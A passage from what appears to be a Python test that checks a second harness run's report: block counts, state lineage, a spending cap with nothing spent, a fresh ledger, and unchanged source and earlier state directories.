    second_out = Path(second["payload"]["out_dir"])
    second_report = json.loads((second_out / "stream_report.json").read_text())
    assert second_report["blocks"] == second_report["blocks_planned"] == 2
    assert second_report["from_state"]["source_state_dir"] == str(pinned)
    assert len(second_report["from_state"]["lineage"]) == 2
    assert second_report["repeated_source_tasks"] == sorted(task_ids)
    assert second_report["plan"]["cap_usd"] == 0.5 and second_result["job"]["spent_usd"] == 0
    assert second_out / "ledger.jsonl" != first_out / "ledger.jsonl"  # fresh job cap, not an absolute old ledger cap
    assert source_before == _tree_fingerprints(seed.out_dir)
    assert first_state_before == _tree_fingerprints(first_out / "state")
    assert not (repo / ".evoh" / "daily_harness").exists()  # no daily promotion/apply
